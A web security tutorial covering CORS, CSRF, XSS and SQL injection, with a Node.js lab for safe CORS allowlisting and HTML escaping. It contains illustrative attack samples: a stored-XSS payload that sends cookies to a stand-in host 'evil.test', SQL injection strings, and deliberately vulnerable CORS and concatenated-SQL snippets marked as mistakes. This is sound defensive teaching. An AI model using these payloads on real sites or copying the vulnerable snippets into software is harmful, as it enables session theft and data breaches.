## Prerequisites and Learning Objectives

Before starting this lesson, make sure you have completed [RBAC, Multi-Tenancy Models, and Tenant Isolation Boundaries](/lesson/rbac-multitenancy-isolation), [Stateful Sessions, Cookies, and Opaque Bearer Tokens](/lesson/sessions-cookies-bearer-tokens), and [Why Databases Exist, the Relational Model, and SQL Foundations](/lesson/why-databases-relational-model).

By the end of this lesson, you will be able to:

- Explain the browser **Same-Origin Policy (SOP)** and trace how **CORS** simple requests versus **`OPTIONS` preflight requests** relax it safely.
- Prove why reflecting an arbitrary `Origin` header alongside `Access-Control-Allow-Credentials: true` destroys authentication boundaries completely.
- Trace **Cross-Site Request Forgery (CSRF)** mechanics and layer `SameSite` cookies, custom headers / anti-CSRF tokens, and `Origin`/`Sec-Fetch-Site` checks.
- Distinguish **Stored, Reflected, and DOM-based XSS**, and apply context-aware output encoding, `Content-Security-Policy (CSP)`, and `X-Content-Type-Options: nosniff`.
- Explain how **SQL Injection** breaks the code/data boundary and why **parameterized queries** (prepared statements) eliminate it at the database protocol level, fitting all of these into the **OWASP Top 10** mental model.

---

## The Motivating Engineering Problem

Suppose you built rock-solid `scrypt` password hashing, opaque digest-backed sessions, and airtight `workspace_id` SQL checks. You deploy your web app and API, and your frontend engineer immediately hits a red error in Chrome DevTools:

```text
Access to fetch at 'https://api.docuflow.example/api/v1/workspaces/ws_acme/documents'
from origin 'https://app.docuflow.example' has been blocked by CORS policy:
No 'Access-Control-Allow-Origin' header is present on the requested resource.
```

Frustrated and under a deadline, a developer copies a "quick fix" from an internet forum:

```ts
// CATASTROPHIC CORS MISCONFIGURATION — NEVER WRITE THIS!
app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', req.headers.origin ?? '*');
  res.setHeader('Access-Control-Allow-Credentials', 'true');
  next();
});
```

The red error disappears! Everyone celebrates—unaware that they just handed **every website on the internet** full read/write access to every logged-in user's DocuFlow account! Any victim who visits `https://evil-blog.example` while logged into DocuFlow silently runs `fetch('https://api.docuflow.example/...', { credentials: 'include' })` in the background, and the browser happily hands all of the victim's confidential documents to the attacker's JavaScript.

Web security bugs rarely break cryptography; they break **browser and parser trust boundaries**. To build safe backends, you must understand the exact rules browsers and SQL parsers follow.

---

## Same-Origin Policy (SOP) and CORS

An **Origin** is the exact triple: `(scheme, host, port)`.

- `https://app.docuflow.example:443` and `https://app.docuflow.example/settings` -> **Same Origin**.
- `https://app.docuflow.example` and `https://api.docuflow.example` -> **Cross-Origin** (different host).
- `http://docuflow.example` and `https://docuflow.example` -> **Cross-Origin** (different scheme).
- `http://localhost:3000` and `http://localhost:5173` -> **Cross-Origin** (different port).

By default, browsers enforce the **Same-Origin Policy (SOP)**: JavaScript running on Origin A **cannot read** responses fetched from Origin B. Without SOP, any random webpage you visit in Tab 2 could `fetch('https://mail.yourcompany.com/inbox')` using your logged-in cookies and read your private email.

**CORS (Cross-Origin Resource Sharing)** is a browser-enforced opt-in mechanism allowing Origin B's server to tell the browser: *"I explicitly trust Origin A to read my responses."* Notice two vital facts:
1. **CORS is enforced by browsers, not by `curl` or servers.** CORS never replaces authentication or authorization—an attacker can always call your API directly from Python or `curl` without sending an `Origin` header. CORS exists strictly to protect **browser users' ambient credentials** (cookies, HTTP Basic auth, intranet IP access).
2. **Browsers split cross-origin requests into two categories:**

### Simple Requests vs. Preflighted (`OPTIONS`) Requests

A cross-origin request is **"simple"** (sent immediately with no prior permission check) only if it uses `GET`, `HEAD`, or `POST` **and** only "CORS-safelisted" headers and `Content-Type` values (`application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain`).

Any request that sends `Content-Type: application/json`, an `Authorization: Bearer ...` header, or uses `PUT`/`PATCH`/`DELETE` triggers a **CORS Preflight (`OPTIONS`) request** first:

```mermaid
sequenceDiagram
    participant Page as "Browser JS (https://app.docuflow.example)"
    participant Browser as "Browser Engine (CORS Enforcer)"
    participant API as "API Server (https://api.docuflow.example)"

    Page->>Browser: "fetch(POST /documents, JSON + Authorization: Bearer)"
    Browser->>API: "OPTIONS /documents + Origin: https://app.docuflow.example + Access-Control-Request-Method: POST + Access-Control-Request-Headers: authorization,content-type"
    API-->>Browser: "204 No Content + Access-Control-Allow-Origin: https://app.docuflow.example + Access-Control-Allow-Methods: GET,POST,PATCH,DELETE + Access-Control-Allow-Headers: authorization,content-type"
    Browser->>API: "POST /documents + Origin + Authorization + JSON body"
    API-->>Browser: "201 Created + Access-Control-Allow-Origin: https://app.docuflow.example + Vary: Origin"
    Browser-->>Page: "Resolves fetch() with JSON response"
```

### Safe CORS Configuration Rules
1. **Maintain an explicit allowlist of exact origins** (e.g., `new Set(['https://app.docuflow.example'])`). Never match with `.startsWith()` or naive regexes like `/docuflow\.example/` (which matches `https://docuflow.example.evil.com`!).
2. **Never reflect arbitrary `req.headers.origin` with `Access-Control-Allow-Credentials: true`.** Notice that browsers intentionally forbid the wildcard `Access-Control-Allow-Origin: *` combined with `Access-Control-Allow-Credentials: true` because it is unsafe—dynamically echoing `req.headers.origin` bypasses the browser's own safety check!
3. **Always send `Vary: Origin`** whenever `Access-Control-Allow-Origin` changes based on the request's `Origin`, so intermediate caches never serve Origin A's CORS header to Origin B.

---

## Cross-Site Request Forgery (CSRF)

Remember that **simple requests** (like an HTML `<form method="POST" action="https://api.bank.example/transfer">`) do **not** trigger a CORS preflight, and browsers automatically attach cookies on cross-site requests unless restricted!

In a **CSRF** attack:
1. Alice is logged into `https://bank.example` with a session cookie.
2. Alice visits `https://evil.example`, which contains an auto-submitting hidden HTML form targeting `https://bank.example/transfer` with `to=attacker&amount=5000`.
3. Alice's browser submits the `POST` **with Alice's session cookie automatically attached**. Even though SOP prevents `evil.example` from *reading* the response, the bank server already executed the wire transfer!

### Layered CSRF Defenses
1. **`Authorization: Bearer` headers (DocuFlow API):** Immune to CSRF because browsers never automatically attach custom `Authorization` headers to cross-site forms or requests.
2. **`SameSite=Lax` (or `Strict`) session cookies:** Blocks browsers from attaching cookies on cross-site `POST`, `PUT`, `DELETE`, and subresource requests (covered in [Stateful Sessions, Cookies, and Opaque Bearer Tokens](/lesson/sessions-cookies-bearer-tokens)). Ensure `GET` endpoints are **strictly read-only (safe)**—if a `GET /delete-account` endpoint mutates state, `SameSite=Lax` will NOT protect it on top-level link clicks!
3. **Fetch Metadata (`Sec-Fetch-Site`) & `Origin` checks:** Modern browsers automatically attach forbidden header `Sec-Fetch-Site: cross-site` (or `same-origin` / `same-site`) on requests. Rejecting state-changing cookie-authenticated requests where `Sec-Fetch-Site === 'cross-site'` blocks CSRF cleanly without extra state.
4. **Synchronizer / Anti-CSRF Tokens:** For traditional server-rendered HTML forms, embed a cryptographically random per-session token in a hidden form field (or custom `X-CSRF-Token` header) and verify it on the server with `timingSafeEqual`.

---

## Cross-Site Scripting (XSS) and Security Headers

While CSRF tricks the browser into *sending* a request, **Cross-Site Scripting (XSS)** injects attacker-controlled JavaScript directly into **your origin**. Once attacker JS executes inside `https://app.docuflow.example`, SOP, CORS, and CSRF protections are completely defeated: the attacker can read DOM contents, issue authenticated API calls, steal `localStorage` tokens, and exfiltrate confidential documents.

### The Three Forms of XSS
1. **Stored (Persistent) XSS:** An attacker saves a document title like `<img src=x onerror="fetch('https://evil.test/?c='+document.cookie)">` into PostgreSQL. Every user who opens the workspace dashboard executes that script.
2. **Reflected XSS:** A URL parameter like `/search?q=<script>...</script>` is interpolated unescaped directly into server-rendered HTML.
3. **DOM-Based XSS:** Client-side JavaScript reads `location.hash` or API JSON and assigns it directly to `element.innerHTML` instead of `element.textContent`.

### Layered Defenses Against XSS and Content Sniffing
1. **Context-aware output encoding:** In HTML templates, escape `&`, `<`, `>`, `"`, and `'`. In modern frontend frameworks, never bypass auto-escaping (`dangerouslySetInnerHTML`, `v-html`) with untrusted input, and validate URLs (`href`) to allow only `https://` or `http://` (blocking `javascript:alert(1)`).
2. **`Content-Security-Policy (CSP)` header:** Tells the browser which script sources are allowed to execute, neutralizing inline `<script>` injections even if an escaping bug slips into production:
   ```http
   Content-Security-Policy: default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self'; frame-ancestors 'none'; base-uri 'none'
   ```
   For pure JSON APIs like DocuFlow's REST endpoints, `Content-Security-Policy: default-src 'none'; frame-ancestors 'none'` guarantees that even if a browser navigates directly to an API URL, zero scripts can run and the response cannot be embedded in a clickjacking `<iframe>`.
3. **`X-Content-Type-Options: nosniff`:** Stops browsers from "MIME-sniffing" a user-uploaded `text/plain` file containing `<html><script>...</script></html>` and executing it as HTML! Always pair `X-Content-Type-Options: nosniff` with `Content-Disposition: attachment` when serving user-uploaded files.
4. **`Strict-Transport-Security` (HSTS):** Instructs browsers to enforce HTTPS exclusively (`max-age=31536000; includeSubDomains`).

---

## SQL Injection and Parameterized Queries

**SQL Injection (SQLi)** occurs whenever untrusted input is concatenated into a SQL command string, allowing user data to break out of a string literal and become **executable SQL syntax**.

Look at a classic vulnerable login query:

```ts
// CATASTROPHIC SQL INJECTION VULNERABILITY!
const sql = `SELECT id, email FROM users WHERE email = '${email}' AND active = true`;
await pool.query(sql);
```

If an attacker submits `email = "' OR '1'='1' --"`, the database parses:

```sql
SELECT id, email FROM users WHERE email = '' OR '1'='1' --' AND active = true
```

The `--` comments out the rest of the query, `OR '1'='1'` matches every row, and with `UNION SELECT` an attacker can dump every table in PostgreSQL!

### Why Parameterized Queries Completely Eliminate SQL Injection
Never try to "sanitize" SQL with regexes or `.replace(/'/g, "''")`. Use **parameterized queries** (PostgreSQL extended query protocol `$1, $2`):

```ts
// SAFE: SQL structure and data travel in completely separate protocol messages
const sql = 'SELECT id, email FROM users WHERE email = $1 AND active = true';
await pool.query(sql, [email]);
```

Inside PostgreSQL, the SQL statement is parsed and compiled into an abstract syntax tree (AST) with `$1` as an opaque **data slot** *before* the parameter value is ever bound. Even if `email` contains `' OR 1=1; DROP TABLE users; --`, PostgreSQL treats every character strictly as a literal string to compare against the `email` column—it can **never** alter the SQL syntax tree.

**One crucial edge case:** SQL parameters (`$1`) work only for **values**, never for **identifiers** (table names, column names, `ORDER BY` direction). When supporting dynamic sorting like `?sort=updated_at&dir=desc`, map user input strictly through an explicit **allowlist dictionary**:

```ts
const SORT_COLUMNS: Record<string, string> = {
  updated_at: 'updated_at',
  title: 'title',
  created_at: 'created_at',
};
const column = SORT_COLUMNS[query.sort] ?? 'updated_at';
const direction = query.dir === 'asc' ? 'ASC' : 'DESC';
// Safe: both `column` and `direction` come strictly from hardcoded constants!
const sql = `SELECT id, title FROM documents WHERE workspace_id = $1 ORDER BY ${column} ${direction}`;
```

---

## The OWASP Top 10 Mental Model

Rather than memorizing a checklist of disconnected trivia, group almost every backend vulnerability under **five root principles** that map directly onto the OWASP Top 10:

```mermaid
flowchart LR
    OWASP["OWASP Security Mental Model"] --> A["1. Broken Access Control (BOLA, CORS, RBAC)"]
    OWASP --> B["2. Cryptographic & Auth Failures (Weak Hash, Session/JWT Bugs)"]
    OWASP --> C["3. Injection & Parser Confusion (SQLi, XSS, Command Injection)"]
    OWASP --> D["4. Security Misconfiguration & Secrets (Default Creds, Debug Stacktraces, Leaked Keys)"]
    OWASP --> E["5. Supply Chain, SSRF & DoS (Unbounded Loops, Vulnerable Deps, Internal Network Probing)"]
```

Every security control you build in Module 5 maps directly to one of these five failure classes.

---

## Executable Local Experiment: Safe CORS Allowlist, Security Headers, and HTML Escaping

Let's run a standalone Node.js 24 HTTP server and test harness that validates exact CORS origin allowlisting, preflight handling, `Vary: Origin`, CSP/`nosniff` security headers, and context-safe HTML escaping against malicious payloads.

**Filename:** `web-security-lab.mjs`
**Dependencies:** Node.js 24 built-ins only (`node:http`, `node:assert/strict`)

**Assembly guide for `web-security-lab.mjs`.** Start with an empty file at this path. Keep the pieces in order, including your answers. Each piece is partial. Append it at the end of the preceding one, preserving indentation and open scopes. The first piece includes the initial imports, if any. Use the full listing only to compare your result.

**1 · Apply response hardening separately from the cross-origin allowlist.**

```js part=build-web-security-cors-csrf-xss-injection-web-security-lab-mjs
import http from 'node:http';
import assert from 'node:assert/strict';

const ALLOWED_ORIGINS = new Set(['https://app.docuflow.example']);

function applySecurityHeaders(res) {
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('Content-Security-Policy', "default-src 'none'; frame-ancestors 'none'");
  res.setHeader('Referrer-Policy', 'no-referrer');
}

function applyCors(req, res) {
  const origin = req.headers.origin;
  res.setHeader('Vary', 'Origin');
  if (origin && ALLOWED_ORIGINS.has(origin)) {
    res.setHeader('Access-Control-Allow-Origin', origin);
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PATCH, DELETE, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Authorization, Content-Type');
    return true;
  }
  return false;
}
```

Inspect which headers are unconditional and which depend on an exact origin match. Vary tells caches the response can change with Origin. A successful CORS check alone grants no application permissions.

::::exercise{id="build-web-security-cors-csrf-xss-injection-web-security-lab-mjs-2" type="your-turn" title="Encode text for an HTML context"}

Continue `web-security-lab.mjs` at the current insertion point. Implement escapeHtml(untrusted) returning a string with ampersand, angle brackets and both quote marks encoded as HTML entities. Avoid double encoding the entities you generate.

:::hint
Start by converting the input to a string. Replace original ampersands first.
:::

:::hint
Use replaceAll for each character. Use quot for double quote and numeric 39 for apostrophe.
:::

:::solution
```js part=build-web-security-cors-csrf-xss-injection-web-security-lab-mjs
function escapeHtml(untrusted) {
  return String(untrusted)
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;');
}
```

Test a literal ampersand followed by an opening bracket. The output should contain one entity for each input character. This encoder is scoped to HTML text. Using textContent is preferable when building DOM nodes.
:::
::::

**3 · Handle preflight before routing ordinary requests.**

```js part=build-web-security-cors-csrf-xss-injection-web-security-lab-mjs
const server = http.createServer((req, res) => {
  applySecurityHeaders(res);
  const corsAllowed = applyCors(req, res);

  if (req.method === 'OPTIONS') {
    res.statusCode = corsAllowed ? 204 : 403;
    res.end();
    return;
  }

  if (req.url === '/api/v1/echo' && req.method === 'GET') {
    res.statusCode = 200;
    res.setHeader('Content-Type', 'application/json; charset=utf-8');
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  res.statusCode = 404;
  res.end('Not Found');
});
```

A preflight asks about a future request and carries no application payload here. Inspect the early return. Unknown paths still need a response so the test client cannot wait indefinitely.

**4 · Start a local server and establish a trusted preflight control.**

```js part=build-web-security-cors-csrf-xss-injection-web-security-lab-mjs
await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
const { port } = server.address();
const baseUrl = `http://127.0.0.1:${port}`;

try {
  // 1. Trusted origin preflight succeeds with exact allowlist match
  const goodPreflight = await fetch(`${baseUrl}/api/v1/echo`, {
    method: 'OPTIONS',
    headers: {
      Origin: 'https://app.docuflow.example',
      'Access-Control-Request-Method': 'POST',
    },
  });
  assert.equal(goodPreflight.status, 204);
  assert.equal(
    goodPreflight.headers.get('access-control-allow-origin'),
    'https://app.docuflow.example'
  );
  assert.equal(goodPreflight.headers.get('vary'), 'Origin');
  console.log('1. Trusted Origin preflight allowed with Vary: Origin.');
```

The Node client exposes raw headers without enforcing browser policy. Verify the allow-origin value and permitted methods. A successful status alone cannot establish a browser would permit the request.

::::exercise{id="build-web-security-cors-csrf-xss-injection-web-security-lab-mjs-5" type="testing-challenge" title="Reject a misleading origin"}

Continue `web-security-lab.mjs` at the current insertion point. Issue OPTIONS to /api/v1/echo with Origin https://app.docuflow.example.evil.test and Access-Control-Request-Method POST. Require 403 and no cross-origin allowance.

:::hint
Compare the entire origin with the previous request, including the hostname suffix.
:::

:::hint
Read access-control-allow-origin from the response Headers. Missing entries return null.
:::

:::solution
```js part=build-web-security-cors-csrf-xss-injection-web-security-lab-mjs
  // 2. Lookalike attacker origin is rejected (no reflection!)
  const evilPreflight = await fetch(`${baseUrl}/api/v1/echo`, {
    method: 'OPTIONS',
    headers: {
      Origin: 'https://app.docuflow.example.evil.test',
      'Access-Control-Request-Method': 'POST',
    },
  });
  assert.equal(evilPreflight.status, 403);
  assert.equal(evilPreflight.headers.get('access-control-allow-origin'), null);
  console.log('2. Lookalike Origin (app.docuflow.example.evil.test) blocked.');
```

A prefix comparison would accept both names. The negative assertion makes accidental reflection visible. Real browsers may withhold the result from script, which is why this test inspects the response directly.
:::
::::

**6 · Inspect response headers and encoded values separately before closing.**

```js part=build-web-security-cors-csrf-xss-injection-web-security-lab-mjs
  // 3. Verify baseline security headers on JSON response
  const apiRes = await fetch(`${baseUrl}/api/v1/echo`, {
    headers: { Origin: 'https://app.docuflow.example' },
  });
  assert.equal(apiRes.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(
    apiRes.headers.get('content-security-policy'),
    "default-src 'none'; frame-ancestors 'none'"
  );
  console.log('3. nosniff and strict CSP verified on API response.');

  // 4. Verify HTML escaping neutralizes stored XSS payload
  const xssPayload = '<img src=x onerror="alert(\'xss\')">';
  const safeHtml = escapeHtml(xssPayload);
  assert.equal(safeHtml.includes('<img'), false);
  console.log('4. Escaped XSS payload safely:', safeHtml);
} finally {
  server.close();
}
```

An encoding bug can remain even when CSP is present. Verify both assertions and make sure cleanup runs on failure. This experiment does not replace server-side authorization or CSRF checks.

::::complete-implementation{id="build-web-security-cors-csrf-xss-injection-web-security-lab-mjs" file="web-security-lab.mjs" title="web-security-lab.mjs" assembled="true"}
```js
import http from 'node:http';
import assert from 'node:assert/strict';

const ALLOWED_ORIGINS = new Set(['https://app.docuflow.example']);

function applySecurityHeaders(res) {
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('Content-Security-Policy', "default-src 'none'; frame-ancestors 'none'");
  res.setHeader('Referrer-Policy', 'no-referrer');
}

function applyCors(req, res) {
  const origin = req.headers.origin;
  res.setHeader('Vary', 'Origin');
  if (origin && ALLOWED_ORIGINS.has(origin)) {
    res.setHeader('Access-Control-Allow-Origin', origin);
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PATCH, DELETE, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Authorization, Content-Type');
    return true;
  }
  return false;
}
function escapeHtml(untrusted) {
  return String(untrusted)
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;');
}
const server = http.createServer((req, res) => {
  applySecurityHeaders(res);
  const corsAllowed = applyCors(req, res);

  if (req.method === 'OPTIONS') {
    res.statusCode = corsAllowed ? 204 : 403;
    res.end();
    return;
  }

  if (req.url === '/api/v1/echo' && req.method === 'GET') {
    res.statusCode = 200;
    res.setHeader('Content-Type', 'application/json; charset=utf-8');
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  res.statusCode = 404;
  res.end('Not Found');
});
await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
const { port } = server.address();
const baseUrl = `http://127.0.0.1:${port}`;

try {
  // 1. Trusted origin preflight succeeds with exact allowlist match
  const goodPreflight = await fetch(`${baseUrl}/api/v1/echo`, {
    method: 'OPTIONS',
    headers: {
      Origin: 'https://app.docuflow.example',
      'Access-Control-Request-Method': 'POST',
    },
  });
  assert.equal(goodPreflight.status, 204);
  assert.equal(
    goodPreflight.headers.get('access-control-allow-origin'),
    'https://app.docuflow.example'
  );
  assert.equal(goodPreflight.headers.get('vary'), 'Origin');
  console.log('1. Trusted Origin preflight allowed with Vary: Origin.');
  // 2. Lookalike attacker origin is rejected (no reflection!)
  const evilPreflight = await fetch(`${baseUrl}/api/v1/echo`, {
    method: 'OPTIONS',
    headers: {
      Origin: 'https://app.docuflow.example.evil.test',
      'Access-Control-Request-Method': 'POST',
    },
  });
  assert.equal(evilPreflight.status, 403);
  assert.equal(evilPreflight.headers.get('access-control-allow-origin'), null);
  console.log('2. Lookalike Origin (app.docuflow.example.evil.test) blocked.');
  // 3. Verify baseline security headers on JSON response
  const apiRes = await fetch(`${baseUrl}/api/v1/echo`, {
    headers: { Origin: 'https://app.docuflow.example' },
  });
  assert.equal(apiRes.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(
    apiRes.headers.get('content-security-policy'),
    "default-src 'none'; frame-ancestors 'none'"
  );
  console.log('3. nosniff and strict CSP verified on API response.');

  // 4. Verify HTML escaping neutralizes stored XSS payload
  const xssPayload = '<img src=x onerror="alert(\'xss\')">';
  const safeHtml = escapeHtml(xssPayload);
  assert.equal(safeHtml.includes('<img'), false);
  console.log('4. Escaped XSS payload safely:', safeHtml);
} finally {
  server.close();
}
```
::::

**Command:**

```bash
node web-security-lab.mjs
```

**Expected Output:**

```text
1. Trusted Origin preflight allowed with Vary: Origin.
2. Lookalike Origin (app.docuflow.example.evil.test) blocked.
3. nosniff and strict CSP verified on API response.
4. Escaped XSS payload safely: &lt;img src=x onerror=&quot;alert(&#39;xss&#39;)&quot;&gt;
```

---

## Common Mistakes and Production Failure Scenarios

1. **Regex bugs in CORS origin matching.** Writing `/^https:\/\/.*\.docuflow\.example/` without the trailing `$` anchor allows `https://a.docuflow.example.attacker.com`. Even with `$`, allowing `*.docuflow.example` means any compromised marketing subdomain or abandoned S3 bucket takeover can attack your production API. Always use an exact `Set<string>` of explicit origins.
2. **Allowing `Origin: null` in CORS.** Sandboxed `<iframe>` pages and local `file://` pages send `Origin: null`. Adding `'null'` to your CORS allowlist lets any attacker spin up `<iframe sandbox="allow-scripts">` to bypass origin checks completely.
3. **Mutating state on `GET` endpoints.** If `GET /api/v1/documents/123/delete` deletes a document, an attacker can embed `<img src="https://api.docuflow.example/api/v1/documents/123/delete">` on any webpage and silently wipe user data despite `SameSite=Lax` protections.
4. **Assuming an ORM makes SQL injection impossible.** While standard repository methods parameterize values automatically, raw escape hatches (`queryBuilder.where(\`title = '\${userInput}'\`)` or `manager.query(...)`) reintroduce full SQL injection immediately. Parameterize **every** dynamic value, always.
5. **Serving user-uploaded files inline from your main app origin.** If a user uploads a malicious SVG (`<svg onload="alert(document.domain)">`) or HTML file and your server serves it inline from `app.docuflow.example`, that file runs with full same-origin XSS privileges! Always serve user files from a separate sandboxed domain or S3 presigned URL with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff`.

---

## Exercises and Knowledge Checks

1. **CORS Audit:** Explain precisely why `Access-Control-Allow-Origin: *` + `Access-Control-Allow-Credentials: true` is rejected by browsers, and why dynamically setting `Access-Control-Allow-Origin: req.headers.origin` + `Access-Control-Allow-Credentials: true` is far worse than `*` without credentials.
2. **SQL Injection Refactor:** A developer wrote:
   ```ts
   const rows = await pool.query(
     `SELECT id, title FROM documents WHERE workspace_id = '${workspaceId}' AND status IN (${statuses.join(',')})`
   );
   ```
   Rewrite this safely in PostgreSQL using parameterized queries (`$1` and `ANY($2::text[])`).
3. **CSRF Analysis:** Does a REST API that authenticates exclusively via `Authorization: Bearer <token>` (never reading cookies) need anti-CSRF synchronizer tokens? Why or why not?
4. **XSS Context Trap:** Escaping `<` and `>` protects HTML body text (`<p>${escaped}</p>`), but why does it **not** protect `<a href="${escaped}">Click</a>` if an attacker passes `javascript:fetch('https://evil.test')`? How do you fix it?

---

## References and Further Reading

- [OWASP Top 10 Web Application Security Risks](https://owasp.org/www-project-top-ten/)
- [OWASP Cheat Sheet Series (XSS, CSRF, SQL Injection)](https://cheatsheetseries.owasp.org/)
- [MDN: Cross-Origin Resource Sharing (CORS)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS)
- [MDN: Content Security Policy (CSP)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)
